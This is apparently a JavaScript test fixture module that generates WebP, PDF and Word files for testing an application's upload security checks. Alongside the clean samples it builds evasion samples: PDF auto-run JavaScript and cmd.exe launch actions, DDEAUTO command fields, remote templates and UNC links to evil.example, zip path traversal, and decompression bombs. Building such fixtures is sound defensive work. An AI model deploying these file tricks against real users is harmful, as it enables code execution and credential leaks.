'use strict';

/** Sample files for the checks: good ones, and ones built to sneak something past the upload checks. */

const zlib = require('node:zlib');

// ---------- WebP ----------

const WEBP = {
  lossy: Buffer.from('UklGRiIAAABXRUJQVlA4IBYAAAAwAQCdASoBAAEADsD+JaQAA3AAAAAA', 'base64'),
  lossless: Buffer.from('UklGRhoAAABXRUJQVlA4TA0AAAAvAAAAEAcQERGIiP4HAA==', 'base64'),
  alpha: Buffer.from('UklGRkoAAABXRUJQVlA4WAoAAAAQAAAAAAAAAAAAQUxQSAwAAAARBxAR/Q9ERP8DAABWUDggGAAAABQBAJ0BKgEAAQAAAP4AAA3AAP7mtQAAAA==', 'base64'),
  animated: Buffer.from('UklGRlIAAABXRUJQVlA4WAoAAAASAAAAAAAAAAAAQU5JTQYAAAD/////AABBTk1GJgAAAAAAAAAAAAAAAAAAAGQAAABWUDhMDQAAAC8AAAAQBxAREYiI/gcA', 'base64'),
};

function riff(chunks) {
  const body = Buffer.concat(chunks.map(([id, data]) => {
    const head = Buffer.alloc(8);
    head.write(id, 0, 'latin1');
    head.writeUInt32LE(data.length, 4);
    return Buffer.concat([head, data, data.length % 2 ? Buffer.alloc(1) : Buffer.alloc(0)]);
  }));
  const head = Buffer.alloc(12);
  head.write('RIFF', 0, 'latin1');
  head.writeUInt32LE(body.length + 4, 4);
  head.write('WEBP', 8, 'latin1');
  return Buffer.concat([head, body]);
}

/** A 1×1 picture carrying EXIF (where phones keep the location). */
WEBP.withExif = (() => {
  const vp8l = WEBP.lossless.subarray(20, 20 + WEBP.lossless.readUInt32LE(16));
  const x = Buffer.alloc(10);
  x[0] = 0x08; // EXIF present
  return riff([['VP8X', x], ['VP8L', vp8l], ['EXIF', Buffer.from('Exif\0\0GPS 13.7563N 100.5018E')]]);
})();

/** A real picture with another file glued on the end (the RIFF size still says 1×1 only). */
WEBP.withTail = Buffer.concat([WEBP.lossless, Buffer.from('PK\x03\x04 hidden.zip')]);

// ---------- PDF ----------

function pdf(objects, { trailer = '/Root 1 0 R', after = '' } = {}) {
  let out = '%PDF-1.7\n';
  objects.forEach((o, i) => {
    out += `${i + 1} 0 obj\n${o}\nendobj\n`;
  });
  return Buffer.concat([Buffer.from(out, 'latin1'), Buffer.from(`trailer\n<< ${trailer} >>\n%%EOF\n${after}`, 'latin1')]);
}

const stream = (dict, data) => Buffer.concat([
  Buffer.from(`<< ${dict} /Length ${data.length} >>\nstream\n`, 'latin1'), data, Buffer.from('\nendstream', 'latin1'),
]).toString('latin1');

const CATALOG = '<< /Type /Catalog /Pages 2 0 R >>';
const PAGES = '<< /Type /Pages /Kids [] /Count 0 >>';

const PDF = {
  ok: pdf([CATALOG, PAGES, stream('/Type /XObject /Subtype /Image /Width 8 /Height 8 /Filter /DCTDecode', Buffer.from('\xff\xd8\xff\xe0 random /JS ( bytes', 'latin1'))]),
  javascript: pdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>', PAGES]),
  hiddenName: pdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /J#61vaScript /J#53 (app.alert(1)) >> >>', PAGES]),
  launch: pdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Launch /F (cmd.exe) >> >>', PAGES]),
  attachment: pdf([CATALOG, PAGES, stream('/Type /EmbeddedFile', Buffer.from('MZ program'))]),
  packed: pdf([CATALOG, PAGES, stream('/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode', zlib.deflateSync(Buffer.from('4 0 << /S /JavaScript /JS (app.alert(1)) >>')))]),
  hiddenInPicture: pdf([CATALOG, PAGES, stream('/Type /XObject /Subtype /Image /Filter /DCTDecode', Buffer.from('5 0 obj << /S /JavaScript /JS 6 0 R >> endobj', 'latin1'))]),
  locked: pdf([CATALOG, PAGES], { trailer: '/Root 1 0 R /Encrypt 3 0 R' }),
  withTail: pdf([CATALOG, PAGES], { after: '<html><script>alert(1)</script></html>' }),
  nulAfterName: pdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript\0/JS\0(app.alert(1)) >> >>', PAGES]),
  fileAttachment: pdf([CATALOG, PAGES, '<< /Type /Annot /Subtype /FileAttachment /Rect [0 0 9 9] /FS 4 0 R >>',
    '<< /Type /Filespec /F (form.exe) /EF << /F 5 0 R >> >>', stream('', Buffer.from('MZ program'))]),
  stackedFilters: pdf([CATALOG, PAGES, stream('/Type /ObjStm /N 1 /First 4 /Filter [/FlateDecode /FlateDecode /ASCII85Decode]',
    zlib.deflateSync(zlib.deflateSync(Buffer.alloc(4 * 1024 * 1024, 'z'))))]),
};

// ---------- Word (.docx) ----------

/** A zip with stored (not packed) entries. */
function zip(entries) {
  const parts = [];
  const central = [];
  let offset = 0;
  for (const e of entries) {
    const data = Buffer.from(e.data);
    const name = Buffer.from(e.name);
    const crc = zlib.crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(e.claimedSize ?? data.length, 22);
    local.writeUInt16LE(name.length, 26);
    parts.push(local, name, data);
    const c = Buffer.alloc(46);
    c.writeUInt32LE(0x02014b50, 0);
    c.writeUInt16LE(20, 4);
    c.writeUInt16LE(20, 6);
    c.writeUInt32LE(crc, 16);
    c.writeUInt32LE(data.length, 20);
    c.writeUInt32LE(e.claimedSize ?? data.length, 24);
    c.writeUInt16LE(name.length, 28);
    c.writeUInt32LE(((e.unixMode ?? 0) << 16) >>> 0, 38);
    c.writeUInt32LE(offset, 42);
    central.push(c, name);
    offset += 30 + name.length + data.length;
  }
  const cd = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...parts, cd, end]);
}

const MAIN = 'application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml';
const CONTENT_TYPES = (main = MAIN, part = 'word/document.xml') => '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
  + '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>'
  + `<Override PartName="/${part}" ContentType="${main}"/></Types>`;
const ROOT_RELS = (part = 'word/document.xml') => '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
  + `<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="${part}"/></Relationships>`;
const DOCUMENT = (body) => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
  + `<w:body>${body}</w:body></w:document>`;
const rels = (inner) => `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${inner}</Relationships>`;

/** A .docx; with `part` the main document is that part and word/document.xml is a harmless decoy. */
function docx({ body = '<w:p><w:r><w:t>แบบฟอร์มขอบัตรใหม่</w:t></w:r></w:p>', main, part, extra = [] } = {}) {
  return zip([
    { name: '[Content_Types].xml', data: CONTENT_TYPES(main, part) },
    { name: '_rels/.rels', data: ROOT_RELS(part) },
    { name: 'word/document.xml', data: DOCUMENT(part ? '<w:p/>' : body) },
    ...(part ? [{ name: part, data: DOCUMENT(body) }] : []),
    ...extra,
  ]);
}

const REL = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
const DDE_FIELD = '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>';

const DOCX = {
  ok: docx({
    extra: [{ name: 'word/_rels/document.xml.rels', data: rels('<Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/" TargetMode="External"/>') }],
  }),
  macro: docx({ extra: [{ name: 'word/vbaProject.bin', data: 'macro' }] }),
  macroType: docx({ main: 'application/vnd.ms-word.document.macroEnabled.main+xml' }),
  remoteTemplate: docx({
    extra: [{ name: 'word/_rels/settings.xml.rels', data: rels('<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>') }],
  }),
  uncPath: docx({
    extra: [{ name: 'word/_rels/document.xml.rels', data: rels('<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="\\\\evil.example\\share" TargetMode="External"/>') }],
  }),
  dde: docx({
    body: '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>',
  }),
  doctype: docx({ body: '<w:p/>', extra: [{ name: 'word/settings.xml', data: '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaa">]><w:settings/>' }] }),
  pathTrick: docx({ extra: [{ name: '../../evil.txt', data: 'x' }] }),
  bomb: docx({ extra: [{ name: 'word/media/big.xml', data: 'x', claimedSize: 2 * 1024 * 1024 * 1024 - 1 }] }),
  withTail: Buffer.concat([docx(), Buffer.from('trailing')]),
  mainElsewhere: docx({ part: 'word/main.dat', body: DDE_FIELD }),
  fieldOutsideWord: docx({ extra: [{ name: 'custom/item1.dat', data: DOCUMENT(DDE_FIELD) }] }),
  fieldInUtf16: docx({ extra: [{ name: 'word/header1.xml', data: Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(DOCUMENT(DDE_FIELD).replace('UTF-8', 'UTF-16'), 'utf16le')]) }] }),
  altChunk: docx({
    body: `<w:altChunk xmlns:r="${REL}" r:id="rId9"/>`,
    extra: [
      { name: 'word/_rels/document.xml.rels', data: rels(`<Relationship Id="rId9" Type="${REL}/aFChunk" Target="import.rtf"/>`) },
      { name: 'word/import.rtf', data: '{\\rtf1 {\\object\\objemb {\\*\\objdata 0105}}}' },
    ],
  }),
  oleObject: docx({ extra: [{ name: 'word/_rels/document.xml.rels', data: rels(`<Relationship Id="rId9" Type="${REL}/oleObject" Target="media/object.dat"/>`) }] }),
};

const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13]);
const JPEG = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46]);

/** A square (or not) WebP of any size, made with the app's own fallback encoder. */
async function makeWebp(width, height) {
  const source = require('node:fs').readFileSync(require('node:path').join(__dirname, '../../public/js/core/webp-lossless.js'), 'utf8');
  const { encodeLosslessWebp } = await import(`data:text/javascript,${encodeURIComponent(source)}`);
  const data = new Uint8ClampedArray(width * height * 4);
  for (let i = 0; i < width * height; i++) {
    data.set([(i * 7) & 255, (i * 3) & 255, 120, 255], i * 4);
  }
  return Buffer.from(await encodeLosslessWebp({ width, height, data }).arrayBuffer());
}

const withObjects = (objects, trailer = '/Root 1 0 R') => pdf([CATALOG, PAGES, ...objects], { trailer });

module.exports = { WEBP, PDF, DOCX, PNG, JPEG, zip, makeWebp, docx, stream, withObjects };
